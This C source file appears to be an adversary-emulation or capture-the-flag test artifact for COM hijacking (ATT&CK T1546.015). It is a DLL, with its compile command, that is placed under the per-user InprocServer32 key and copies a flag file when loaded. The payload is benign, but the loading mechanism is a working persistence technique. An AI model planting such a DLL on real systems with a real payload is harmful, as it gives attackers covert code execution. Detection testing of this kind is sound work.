/*
 * T1546.015 – COM Hijacking Payload DLL
 * Placed in HKCU InprocServer32 path to intercept a COM class lookup.
 * Compile: x86_64-w64-mingw32-gcc -shared -o com_payload.dll com_payload.c
 */
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID r) {
    if (reason == DLL_PROCESS_ATTACH)
        CopyFileA("C:\\Windows\\System32\\flag_T1546_015.txt",
                  "C:\\Users\\Public\\flag.txt", FALSE);
    return TRUE;
}
/* Standard COM exports */
__declspec(dllexport) HRESULT DllGetClassObject(void*r,void*i,void**p){return 0x80004002;}
__declspec(dllexport) HRESULT DllCanUnloadNow(void){return 0;}
